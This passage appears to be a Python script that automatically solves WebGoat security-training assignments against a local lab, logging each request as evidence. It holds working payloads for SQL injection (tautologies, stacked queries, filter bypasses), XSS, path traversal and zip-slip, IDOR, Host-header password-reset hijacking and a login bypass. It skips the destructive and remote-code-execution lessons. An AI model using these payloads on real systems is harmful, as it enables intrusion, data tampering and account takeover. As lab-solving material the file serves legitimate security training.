# SQL injection (read-only or published lesson write only)
# ---------------------------------------------------------------------------


@attempt("sql-injection-2", "SqlInjection", "SqlInjectionLesson2")
def sql_injection_2(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/SqlInjection/attack2",
                    {"query": "SELECT department FROM employees WHERE userid=96134;"},
                )
            ]
        )
    )


@attempt("sql-injection-3", "SqlInjection", "SqlInjectionLesson3")
def sql_injection_3(c: Client) -> Outcome:
    r = c.post(
        "/WebGoat/SqlInjection/attack3",
        {"query": "UPDATE employees SET department='Sales' WHERE last_name='Barnett'"},
    )
    # Restore the seed value through the same arbitrary-update endpoint.
    c.post(
        "/WebGoat/SqlInjection/attack3",
        {"query": "UPDATE employees SET department='Development' WHERE last_name='Barnett'"},
    )
    return Outcome(r.lesson_completed, note="department changed for the assignment, then restored")


@attempt("sql-injection-4", "SqlInjection", "SqlInjectionLesson4")
def sql_injection_4(c: Client) -> Outcome:
    r = c.post(
        "/WebGoat/SqlInjection/attack4",
        {"query": "ALTER TABLE employees ADD COLUMN phone varchar(20)"},
    )
    # Best-effort cleanup; the cleanup request may itself return failed.
    c.post("/WebGoat/SqlInjection/attack4", {"query": "ALTER TABLE employees DROP COLUMN phone"})
    return Outcome(r.lesson_completed, note="schema column added for the assignment, then removed")


@attempt("sql-injection-5a", "SqlInjection", "SqlInjectionLesson5a")
def sql_injection_5a(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/SqlInjection/assignment5a",
                    {"account": "'", "operator": "OR", "injection": "'1' = '1"},
                )
            ]
        )
    )


@attempt("sql-injection-5b", "SqlInjection", "SqlInjectionLesson5b")
def sql_injection_5b(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/SqlInjection/assignment5b",
                    {"login_count": "0", "userid": "0 OR 1=1"},
                )
            ]
        )
    )


@attempt("sql-injection-6a", "SqlInjectionAdvanced", "SqlInjectionLesson6a")
def sql_injection_6a(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/SqlInjectionAdvanced/attack6a",
                    {"userid_6a": "Smith'; SELECT * from user_system_data; --"},
                )
            ]
        )
    )


@attempt("sql-injection-6b", "SqlInjectionAdvanced", "SqlInjectionLesson6b")
def sql_injection_6b(c: Client) -> Outcome:
    return Outcome(
        _any_completed([c.post("/WebGoat/SqlInjectionAdvanced/attack6b", {"userid_6b": "passW0rD"})])
    )


@attempt("sql-injection-9", "SqlInjection", "SqlInjectionLesson9")
def sql_injection_9(c: Client) -> Outcome:
    # Only John's salary is raised; the endpoint commits only when all other
    # salaries keep their sum.  Restore the seed salary through attack3.
    r = c.post(
        "/WebGoat/SqlInjection/attack9",
        {
            "name": "Smith",
            "auth_tan": (
                "3SL99A'; UPDATE employees SET salary=99999 "
                "WHERE auth_tan='3SL99A' --"
            ),
        },
    )
    if r.lesson_completed:
        c.post(
            "/WebGoat/SqlInjection/attack3",
            {"query": "UPDATE employees SET salary=64350 WHERE auth_tan='3SL99A'"},
        )
    return Outcome(
        r.lesson_completed,
        note="John's salary raised in the assignment transaction, then restored to the seed value",
    )


@attempt("sql-injection-5-grant", "SqlInjection", "SqlInjectionLesson5")
def sql_injection_5(c: Client) -> Outcome:
    r = c.post(
        "/WebGoat/SqlInjection/attack5",
        {"query": "GRANT SELECT ON grant_rights TO unauthorized_user"},
    )
    if r.lesson_completed:
        # Best-effort reversal; the endpoint may reject a non-query statement.
        c.post(
            "/WebGoat/SqlInjection/attack5",
            {"query": "REVOKE SELECT ON grant_rights FROM unauthorized_user"},
        )
    return Outcome(
        r.lesson_completed,
        note="temporary GRANT for the assignment; REVOKE attempted immediately after",
    )


@attempt("sql-injection-8", "SqlInjection", "SqlInjectionLesson8")
def sql_injection_8(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/SqlInjection/attack8",
                    {"name": "Smith", "auth_tan": "3SL99A' OR '1' = '1"},
                )
            ]
        )
    )


@attempt("sql-injection-10a", "SqlInjectionMitigations", "SqlInjectionLesson10a")
def sql_injection_10a(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/SqlInjectionMitigations/attack10a",
                    {
                        "field1": "getConnection",
                        "field2": "PreparedStatement",
                        "field3": "prepareStatement",
                        "field4": "?",
                        "field5": "?",
                        "field6": "setString",
                        "field7": "setString",
                    },
                )
            ]
        )
    )


@attempt("sql-injection-10b", "SqlInjectionMitigations", "SqlInjectionLesson10b")
def sql_injection_10b(c: Client) -> Outcome:
    code = (
        'try { Connection connection = DriverManager.getConnection(DBURL); '
        'String query = "SELECT * FROM users WHERE name = ?"; '
        "PreparedStatement ps = connection.prepareStatement(query); "
        'ps.setString(1, "udjat"); ps.executeQuery(); } catch (Exception e) {}'
    )
    return Outcome(
        _any_completed([c.post("/WebGoat/SqlInjectionMitigations/attack10b", {"editor": code})])
    )


@attempt("sql-injection-12a", "SqlInjectionMitigations", "SqlInjectionLesson12a")
def sql_injection_12a(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [c.post("/WebGoat/SqlInjectionMitigations/attack12a", {"ip": "104.130.219.202"})]
        )
    )


@attempt("sql-only-input-validation", "SqlInjectionMitigations", "SqlOnlyInputValidation")
def sql_only_input(c: Client) -> Outcome:
    payload = "Smith';SELECT/**/*/**/from/**/user_system_data;--"
    return Outcome(
        _any_completed(
            [c.post("/WebGoat/SqlOnlyInputValidation/attack", {"userid_sql_only_input_validation": payload})]
        )
    )


@attempt("sql-only-input-validation-keywords", "SqlInjectionMitigations", "SqlOnlyInputValidationOnKeywords")
def sql_only_keywords(c: Client) -> Outcome:
    payload = "Smith';SESELECTLECT/**/*/**/FRFROMOM/**/user_system_data;--"
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/SqlOnlyInputValidationOnKeywords/attack",
                    {"userid_sql_only_input_validation_on_keywords": payload},
                )
            ]
        )
    )


@attempt("sql-injection-advanced-quiz", "SqlInjectionAdvanced", "SqlInjectionQuiz")
def sql_advanced_quiz(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/SqlInjectionAdvanced/quiz",
                    {
                        "question_0_solution": "Solution 4",
                        "question_1_solution": "Solution 3",
                        "question_2_solution": "Solution 2",
                        "question_3_solution": "Solution 3",
                        "question_4_solution": "Solution 4",
                    },
                )
            ]
        )
    )


@attempt(
    "sql-injection-10-drop",
    "SqlInjection",
    "SqlInjectionLesson10",
    skip="published solution drops access_log; destructive DDL, prohibited by the red line",
)
def sql_injection_10(c: Client) -> Outcome:
    return Outcome(False, note="skipped DROP TABLE")


# ---------------------------------------------------------------------------
# XSS
# ---------------------------------------------------------------------------


@attempt("xss-lesson1", "CrossSiteScripting", "CrossSiteScriptingLesson1")
def xss_lesson1(c: Client) -> Outcome:
    return Outcome(
        _any_completed([c.post("/WebGoat/CrossSiteScripting/attack1", {"checkboxAttack1": "value"})])
    )


@attempt("xss-reflected-5a", "CrossSiteScripting", "CrossSiteScriptingLesson5a")
def xss_reflected(c: Client) -> Outcome:
    payload = "<script>alert(42)</script>4128 3214 0002 1999"
    return Outcome(
        _any_completed(
            [
                c.get(
                    "/WebGoat/CrossSiteScripting/attack5a"
                    "?QTY1=1&QTY2=1&QTY3=1&QTY4=1&field2=111&field1="
                    + urllib.parse.quote(payload)
                )
            ]
        )
    )


@attempt("xss-dom-phone-home", "CrossSiteScripting", "DOMCrossSiteScripting+Verifier")
def xss_dom(c: Client) -> Outcome:
    number = _phone_home_number(c)
    if number is None:
        return Outcome(False, note="phone-home did not return a random value")
    follow = c.post("/WebGoat/CrossSiteScripting/dom-follow-up", {"successMessage": number})
    return Outcome(_any_completed([follow]), note="phone-home number submitted to verifier")


@attempt("xss-stored", "CrossSiteScriptingStored", "StoredXssComments")
def xss_stored(c: Client) -> Outcome:
    payload = '{"text":"someTextHere<script>webgoat.customjs.phoneHome()</script>MoreTextHere"}'
    return Outcome(
        _any_completed(
            [
                c.raw(
                    "/WebGoat/CrossSiteScriptingStored/stored-xss",
                    payload,
                    "application/json",
                )
            ]
        )
    )


@attempt("xss-stored-follow-up", "CrossSiteScriptingStored", "StoredCrossSiteScriptingVerifier")
def xss_stored_follow_up(c: Client) -> Outcome:
    number = _phone_home_number(c)
    if number is None:
        return Outcome(False, note="DOM phone-home did not return randValue")
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/CrossSiteScriptingStored/stored-xss-follow-up",
                    {"successMessage": number},
                )
            ]
        ),
        note="randValue obtained from the live DOM XSS phone-home response",
    )


@attempt("xss-mitigation-3", "CrossSiteScriptingMitigation", "CrossSiteScriptingLesson3")
def xss_mitigation_3(c: Client) -> Outcome:
    code = (
        '<%@ taglib prefix="e" uri="https://www.owasp.org/index.php/OWASP_Java_Encoder_Project" %>'
        "<html><body><table><tbody>"
        "<tr><td>First</td><td>${e:forHtml(param.first_name)}</td></tr>"
        "<tr><td>Last</td><td>${e:forHtml(param.last_name)}</td></tr>"
        "</tbody></table></body></html>"
    )
    return Outcome(_any_completed([c.post("/WebGoat/CrossSiteScripting/attack3", {"editor": code})]))


@attempt("xss-mitigation-4", "CrossSiteScriptingMitigation", "CrossSiteScriptingLesson4")
def xss_mitigation_4(c: Client) -> Outcome:
    code = (
        'Policy.getInstance("antisamy-slashdot.xml"); '
        "new AntiSamy(); "
        'CleanResults cr = new AntiSamy().scan(newComment, "antisamy-slashdot.xml"); '
        "MyCommentDAO.addComment(threadID, userID).getCleanHTML());"
    )
    return Outcome(_any_completed([c.post("/WebGoat/CrossSiteScripting/attack4", {"editor2": code})]))


# ---------------------------------------------------------------------------
# Path traversal
# ---------------------------------------------------------------------------


@attempt("path-upload", "PathTraversal", "ProfileUpload")
def path_upload(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.multipart(
                    "/WebGoat/PathTraversal/profile-upload",
                    {"fullName": "../John Doe"},
                    {"uploadedFile": ("../picture.jpg", b"an image", "text/plain")},
                )
            ]
        )
    )


@attempt("path-upload-fix", "PathTraversal", "ProfileUploadFix")
def path_upload_fix(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.multipart(
                    "/WebGoat/PathTraversal/profile-upload-fix",
                    {"fullNameFix": "..././John Doe"},
                    {"uploadedFileFix": ("../picture.jpg", b"an image", "text/plain")},
                )
            ]
        )
    )


@attempt("path-remove-user-input", "PathTraversal", "ProfileUploadRemoveUserInput")
def path_remove(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.multipart(
                    "/WebGoat/PathTraversal/profile-upload-remove-user-input",
                    {"fullNameFix": "John Doe"},
                    {"uploadedFileRemoveUserInput": ("../picture.jpg", b"an image", "text/plain")},
                )
            ]
        )
    )


@attempt("path-retrieval", "PathTraversal", "ProfileUploadRetrieval")
def path_retrieval(c: Client) -> Outcome:
    read = c.get(
        "/WebGoat/PathTraversal/random-picture"
        "?id=%2E%2E%2F%2E%2E%2Fpath-traversal-secret"
    )
    secret = hashlib.sha512(b"udjatlab").hexdigest()
    submit = c.post("/WebGoat/PathTraversal/random", {"secret": secret})
    return Outcome(_any_completed([submit]), note=f"traversal read HTTP {read.status}")


@attempt("path-zip-slip", "PathTraversal", "ProfileZipSlip")
def path_zip_slip(c: Client) -> Outcome:
    import io

    # The extraction root is /tmp/<username><random>; two levels up reaches /.
    profile = Path.home() / ".webgoat-2025.3" / "PathTraversal" / "udjatlab" / "zip-slip.jpg"
    entry = "../../" + str(profile).lstrip("/")
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(entry, b"udjat-zip-slip")
    return Outcome(
        _any_completed(
            [
                c.multipart(
                    "/WebGoat/PathTraversal/zip-slip",
                    {},
                    {"uploadedFileZipSlip": ("udjat.zip", buf.getvalue(), "application/zip")},
                )
            ]
        ),
        note="archive entry traverses to the profile directory",
    )


# ---------------------------------------------------------------------------
# Access control
# ---------------------------------------------------------------------------


@attempt("access-hidden-menu", "MissingFunctionAC", "MissingFunctionACHiddenMenus")
def access_hidden(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/access-control/hidden-menu",
                    {"hiddenMenu1": "Users", "hiddenMenu2": "Config"},
                )
            ]
        )
    )


@attempt(
    "access-users-add",
    "MissingFunctionAC",
    "MissingFunctionACUsers",
    skip="helper request creates a lab user; it returns a user object, not an assignment completion",
)
def access_users(c: Client) -> Outcome:
    return Outcome(False, note="helper, not an assignment")


@attempt("access-user-hash", "MissingFunctionAC", "MissingFunctionYourHash")
def access_hash(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/access-control/user-hash",
                    {"userHash": "SVtOlaa+ER+w2eoIIVE5/77umvhcsh5V8UyDLUa1Itg="},
                )
            ]
        )
    )


@attempt("access-user-hash-admin", "MissingFunctionAC", "MissingFunctionACYourHashAdmin")
def access_hash_admin(c: Client) -> Outcome:
    salted = "doesnotreallymatter" + "DeliberatelyInsecure1235" + "Jerry"
    digest = base64.b64encode(hashlib.sha256(salted.encode()).digest()).decode()
    return Outcome(
        _any_completed([c.post("/WebGoat/access-control/user-hash-fix", {"userHash": digest})])
    )


# ---------------------------------------------------------------------------
# IDOR
# ---------------------------------------------------------------------------


def _idor_client(parent: Client | None = None) -> Client:
    password = os.environ.get("WEBGOAT_PASSWORD")
    if not password:
        password = DEFAULT_PASSWORD_FILE.read_text(encoding="utf-8").strip()
    # IDOR endpoints require both the WebGoat container session and the lesson session.
    other = login(password, Client())
    if parent is not None:
        # One evidence trail per attempt. A secondary client holds the only
        # record of what the attempt actually sent; without this the three IDOR
        # rows were written as `passed` with `requests: []` in the 2026-11-14
        # evidence file — a success the file could not show.
        other.log = parent.log
    result = other.post("/WebGoat/IDOR/login", {"username": "tom", "password": "cat"})
    if not result.lesson_completed:
        raise RuntimeError("IDOR lesson login failed")
    return other


@attempt("idor-login", "IDOR", "IDORLogin")
def idor_login(c: Client) -> Outcome:
    return Outcome(_any_completed([c.post("/WebGoat/IDOR/login", {"username": "tom", "password": "cat"})]))


@attempt("idor-own-alt-path", "IDOR", "IDORViewOwnProfileAltUrl")
def idor_own_alt(c: Client) -> Outcome:
    other = _idor_client(c)
    return Outcome(
        _any_completed(
            [other.post("/WebGoat/IDOR/profile/alt-path", {"url": "WebGoat/IDOR/profile/2342384"})]
        )
    )


@attempt("idor-other-profile", "IDOR", "IDORViewOtherProfile")
def idor_other(c: Client) -> Outcome:
    other = _idor_client(c)
    return Outcome(_any_completed([other.get("/WebGoat/IDOR/profile/2342388")]))


@attempt("idor-edit-other", "IDOR", "IDOREditOtherProfile")
def idor_edit(c: Client) -> Outcome:
    other = _idor_client(c)
    return Outcome(
        _any_completed(
            [
                other.request(
                    "PUT",
                    "/WebGoat/IDOR/profile/2342388",
                    body=json.dumps({"userId": "2342388", "color": "red", "role": 1}),
                    content_type="application/json",
                )
            ]
        )
    )


@attempt("idor-diff-attributes", "IDOR", "IDORDiffAttributes")
def idor_diff(c: Client) -> Outcome:
    return Outcome(
        _any_completed([c.post("/WebGoat/IDOR/diff-attributes", {"attributes": "userId,role"})])
    )


@attempt("idor-own-profile", "IDOR", "IDORViewOwnProfile")
def idor_own_profile(c: Client) -> Outcome:
    other = _idor_client(c)
    r = other.get("/WebGoat/IDOR/profile")
    data = r.json if isinstance(r.json, dict) else {}
    # No manual merge: `_idor_client(c)` already shares the attempt's log list,
    # and extending a list with itself would duplicate every recorded request.
    return Outcome(
        bool(data.get("userId")),
        note="profile render confirmed; this endpoint has no lessonCompleted oracle",
    )


# ---------------------------------------------------------------------------
# Password reset
# ---------------------------------------------------------------------------


@attempt("password-simple-mail", "PasswordReset", "SimpleMailAssignment")
def password_simple(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/PasswordReset/simple-mail",
                    {"email": "udjatlab@webgoat.org", "password": "baltajdu"},
                )
            ]
        )
    )


@attempt("password-questions", "PasswordReset", "QuestionsAssignment")
def password_questions(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [c.post("/WebGoat/PasswordReset/questions", {"username": "tom", "securityQuestion": "purple"})]
        )
    )


@attempt("password-security-questions", "PasswordReset", "SecurityQuestionAssignment")
def password_security(c: Client) -> Outcome:
    first = c.post(
        "/WebGoat/PasswordReset/SecurityQuestions",
        {"question": "What is your favorite animal?"},
    )
    second = c.post(
        "/WebGoat/PasswordReset/SecurityQuestions",
        {"question": "In what year was your mother born?"},
    )
    return Outcome(_any_completed([first, second]))


@attempt("password-reset-link", "PasswordReset", "ResetLinkAssignment")
def password_reset_link(c: Client) -> Outcome:
    password = os.environ.get("WEBGOAT_PASSWORD")
    if not password:
        password = DEFAULT_PASSWORD_FILE.read_text(encoding="utf-8").strip()
    forgot = c.post(
        "/WebGoat/PasswordReset/ForgotPassword/create-password-reset-link",
        {"email": "tom@webgoat-cloud.org"},
        headers={"Host": f"127.0.0.1:9090"},
    )
    wolf = Client(port=9090)
    wolf.post("/WebWolf/login", {"username": "udjatlab", "password": password})
    traces = wolf.get("/WebWolf/requests")
    c.log.extend(wolf.log)
    match = re.search(
        r"/WebWolf/PasswordReset/reset/reset-password/([0-9a-f-]{36})", traces.text
    )
    if not match:
        return Outcome(False, note="reset UUID was not present in the local WebWolf trace")
    link = match.group(1)
    changed = c.post(
        "/WebGoat/PasswordReset/reset/change-password",
        {"resetLink": link, "password": "udjatNewPass1"},
    )
    result = c.post(
        "/WebGoat/PasswordReset/reset/login",
        {"email": "tom@webgoat-cloud.org", "password": "udjatNewPass1"},
    )
    return Outcome(
        _any_completed([result]),
        note=f"Host spoof triggered local WebWolf trace; forgot={forgot.status}, change={changed.status}",
    )


# ---------------------------------------------------------------------------
# Challenges
# ---------------------------------------------------------------------------


@attempt("challenge1", "Challenge1", "Assignment1")
def challenge1(c: Client) -> Outcome:
    logo = c.get("/WebGoat/challenge/logo")
    if logo.status != 200 or len(logo.data) < 81220:
        return Outcome(False, note=f"logo fetch failed ({logo.status}, {len(logo.data)} bytes)")
    pin = logo.data[81216:81220].decode("ascii", "replace")
    password = f"!!webgoat_admin_{pin}!!"
    return Outcome(
        _any_completed(
            [c.post("/WebGoat/challenge/1", {"username": "admin", "password": password})]
        ),
        note="PIN extracted from the published PNG bytes, not OCR",
    )


@attempt("challenge5", "Challenge5", "Assignment5")
def challenge5(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/challenge/5",
                    {"username_login": "Larry", "password_login": "' OR '1'='1"},
                )
            ]
        )
    )


@attempt("challenge7", "Challenge7", "Assignment7")
def challenge7(c: Client) -> Outcome:
    return Outcome(
        _any_completed([c.post("/WebGoat/challenge/7", {"email": "webgoat@webgoat-cloud.net"})])
    )


@attempt(
    "challenge8",
    "Challenge8",
    "Assignment8",
    skip="the only mapping is GET, but the success branch is unreachable because GET always returns the login error; POST returns 405",
)
def challenge8(c: Client) -> Outcome:
    return Outcome(False, note="unreachable challenge branch in WebGoat 2025.3 source")


@attempt("challenge1-flag", "Challenge1", "FlagController-1", skip="flag is in challenge1 feedback; optional flag submit")
def challenge1_flag(c: Client) -> Outcome:
    return Outcome(False, note="optional flag receipt, not assignment")


# ---------------------------------------------------------------------------
# WebWolf
# ---------------------------------------------------------------------------


@attempt("webwolf-mail", "WebWolfIntroduction", "MailAssignment")
def webwolf_mail(c: Client) -> Outcome:
    send = c.post("/WebGoat/WebWolf/mail/send", {"email": "udjatlab@webgoat.org"})
    submit = c.post("/WebGoat/WebWolf/mail", {"uniqueCode": "baltajdu"})
    return Outcome(_any_completed([send, submit]))


@attempt("webwolf-landing", "WebWolfIntroduction", "LandingAssignment")
def webwolf_landing(c: Client) -> Outcome:
    return Outcome(_any_completed([c.post("/WebGoat/WebWolf/landing", {"uniqueCode": "baltajdu"})]))


# ---------------------------------------------------------------------------
# Cryptography
# ---------------------------------------------------------------------------


@attempt("crypto-xor", "Cryptography", "XOREncodingAssignment")
def crypto_xor(c: Client) -> Outcome:
    return Outcome(
        _any_completed([c.post("/WebGoat/crypto/encoding/xor", {"answer_pwd1": "databasepassword"})])
    )


@attempt("crypto-basic-auth", "Cryptography", "EncodingAssignment")
def crypto_basic(c: Client) -> Outcome:
    r = c.get("/WebGoat/crypto/encoding/basic")
    match = re.search(r"Authorization: Basic\s*([A-Za-z0-9+/=]+)", r.text)
    if not match:
        return Outcome(False, note="basic authorization sample not returned")
    try:
        decoded = base64.b64decode(match.group(1)).decode()
        user, password = decoded.split(":", 1)
    except Exception as exc:
        return Outcome(False, note=f"could not decode sample: {exc}")
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/crypto/encoding/basic-auth",
                    {"answer_user": user, "answer_pwd": password},
                )
            ]
        )
    )


@attempt("crypto-hashing", "Cryptography", "HashingAssignment")
def crypto_hashing(c: Client) -> Outcome:
    md5 = c.get("/WebGoat/crypto/hashing/md5").text.strip()
    sha = c.get("/WebGoat/crypto/hashing/sha256").text.strip()
    candidates = ("secret", "admin", "password", "123456", "passw0rd")
    md5_map = {hashlib.md5(x.encode()).hexdigest().upper(): x for x in candidates}
    sha_map = {hashlib.sha256(x.encode()).hexdigest().upper(): x for x in candidates}
    if md5.upper() not in md5_map or sha.upper() not in sha_map:
        return Outcome(False, note=f"hash candidates missed md5={md5[:8]} sha={sha[:8]}")
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/crypto/hashing",
                    {"answer_pwd1": md5_map[md5.upper()], "answer_pwd2": sha_map[sha.upper()]},
                )
            ]
        )
    )


@attempt("crypto-secure-defaults", "Cryptography", "SecureDefaultsAssignment")
def crypto_defaults(c: Client) -> Outcome:
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/crypto/secure/defaults",
                    {
                        "secretFileName": "default_secret",
                        "secretText": "Leaving passwords in docker images is not so secure",
                    },
                )
            ]
        )
    )


@attempt("crypto-signing", "Cryptography", "SigningAssignment")
def crypto_signing(c: Client) -> Outcome:
    try:
        from cryptography.hazmat.primitives import hashes, serialization
        from cryptography.hazmat.primitives.asymmetric import padding
    except Exception as exc:
        return Outcome(False, note=f"cryptography unavailable: {exc}")
    pem = c.get("/WebGoat/crypto/signing/getprivate")
    if pem.status != 200 or "BEGIN PRIVATE KEY" not in pem.text:
        return Outcome(False, note=f"private key fetch failed ({pem.status})")
    try:
        key = serialization.load_pem_private_key(pem.text.encode(), password=None)
        nums = key.public_key().public_numbers()
        raw = nums.n.to_bytes((nums.n.bit_length() + 7) // 8, "big")
        if raw and raw[0] & 0x80:
            raw = b"\x00" + raw
        modulus = raw.hex().upper()
        signature = base64.b64encode(
            key.sign(modulus.encode(), padding.PKCS1v15(), hashes.SHA256())
        ).decode()
    except Exception as exc:
        return Outcome(False, note=f"signing failed: {exc}")
    return Outcome(
        _any_completed(
            [
                c.post(
                    "/WebGoat/crypto/signing/verify",
                    {"modulus": modulus, "signature": signature},
                )
            ]
        )
    )


# ---------------------------------------------------------------------------
# Explicitly blocked RCE-class assignments (surface attempts only)
# ---------------------------------------------------------------------------


@attempt(
    "deserialization-benign",
    "InsecureDeserialization",
    "InsecureDeserializationTask",
    skip="assignment oracle requires VulnerableTaskHolder with sleep/ping command execution; only a benign serialized String is sent",
)
def deserialization_benign(c: Client) -> Outcome:
    # Java serialization of String "udjat": aced0005 740005 udjat.
    token = "rO0ABXQABXVkamF0"
    r = c.post("/WebGoat/InsecureDeserialization/task", {"token": token})
    return Outcome(r.lesson_completed, note="benign String stream; no gadget and no command")


@attempt(
    "vulnerable-components-rce",
    "VulnerableComponents",
    "VulnerableComponentsLesson",
    skip="published solution is XStream/ProcessBuilder calc.exe command execution (RCE); prohibited",
)
def vulnerable_components(c: Client) -> Outcome:
    return Outcome(False, note="not run: RCE payload")


# ---------------------------------------------------------------------------
# Runner
# ---------------------------------------------------------------------------


def run_attempts(only: list[str], dry_run: bool = False) -> int:
    password = os.environ.get("WEBGOAT_PASSWORD")
    if not password:
        password = DEFAULT_PASSWORD_FILE.read_text(encoding="utf-8").strip()
    c = login(password)
    print(f"logged in to {BASE}; {len(ATTEMPTS)} attempts defined", flush=True)
    selected = [
        a
        for a in ATTEMPTS
        if not only or any(term.lower() in (a.name + " " + a.lesson + " " + a.assignment).lower() for term in only)
    ]
    results: list[dict[str, Any]] = []
    passed = failed = skipped = errors = 0
    started = datetime.now(timezone.utc)
    for idx, item in enumerate(selected, 1):
        prefix = f"[{idx:02d}/{len(selected):02d}] {item.name}"
        if item.skip:
            skipped += 1
            print(f"SKIP {prefix}: {item.skip}", flush=True)
            results.append(
                {
                    "name": item.name,
                    "lesson": item.lesson,
                    "assignment": item.assignment,
                    "status": "skipped",
                    "reason": item.skip,
                }
            )
            continue
        if dry_run:
            print(f"DRY  {prefix}", flush=True)
            continue
        c.log = []
        try:
            outcome = item.fn(c) or Outcome()
            completed = outcome.success
            # The function usually returns an explicit value; if not, inspect
            # the recorded responses through the last response of each step.
            if completed is None:
                completed = any(
                    entry.get("response_json", {}).get("lessonCompleted")
                    for entry in c.log
                    if isinstance(entry.get("response_json"), dict)
                )
            # Evidence guard: a pass has to show the request that earned it.
            # The three IDOR attempts used a second client and returned
            # `passed` with an empty request log, which is indistinguishable
            # from a claim. Fail closed instead of writing an unsupported pass.
            if completed and not c.log:
                raise RuntimeError(
                    "evidence guard: success reported with no recorded request")
            status = "passed" if completed else "failed"
            if completed:
                passed += 1
            else:
                failed += 1
            print(
                f"{status.upper():6} {prefix}"
                + (f" ({outcome.note})" if outcome.note else ""),
                flush=True,
            )
            results.append(
                {
                    "name": item.name,
                    "lesson": item.lesson,
                    "assignment": item.assignment,
                    "status": status,
                    "note": outcome.note,
                    "requests": c.log,
                }
            )
        except Exception as exc:
            errors += 1
            print(f"ERROR  {prefix}: {type(exc).__name__}: {exc}", flush=True)
            results.append(
                {
                    "name": item.name,
                    "lesson": item.lesson,
                    "assignment": item.assignment,
                    "status": "error",
                    "error": f"{type(exc).__name__}: {exc}",
                    "requests": c.log,
                }
            )
    finished = datetime.now(timezone.utc)
    summary = {
        "generated_at": started.isoformat(),
        "finished_at": finished.isoformat(),
        "target": BASE,
        "attempts": len(selected),
        "passed": passed,
        "failed": failed,
        "skipped": skipped,
        "errors": errors,
        "results": results,
    }
    EVIDENCE_DIR.mkdir(parents=True, exist_ok=True)
    stamp = started.strftime("%Y%m%dT%H%M%SZ")
    evidence_path = EVIDENCE_DIR / f"solve-{stamp}.json"
    evidence_path.write_text(json.dumps(summary, indent=2, ensure_ascii=False), encoding="utf-8")
    print(
        f"summary: {passed} passed, {failed} failed, {skipped} skipped, {errors} errors; "
        f"evidence {evidence_path}",
        flush=True,
    )
    return 0 if errors == 0 else 1


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--only", nargs="*", default=[], help="filter by name/lesson/assignment substring")
    parser.add_argument("--list", action="store_true", help="list attempts and exit")
    parser.add_argument("--dry-run", action="store_true", help="list selected attempts without requests")
    args = parser.parse_args()
    if args.list:
        for item in ATTEMPTS:
            flag = f" SKIP: {item.skip}" if item.skip else ""
            print(f"{item.name:38} {item.lesson:28} {item.assignment}{flag}")
        return 0
    return run_attempts(args.only, args.dry_run)


if __name__ == "__main__":
    raise SystemExit(main())
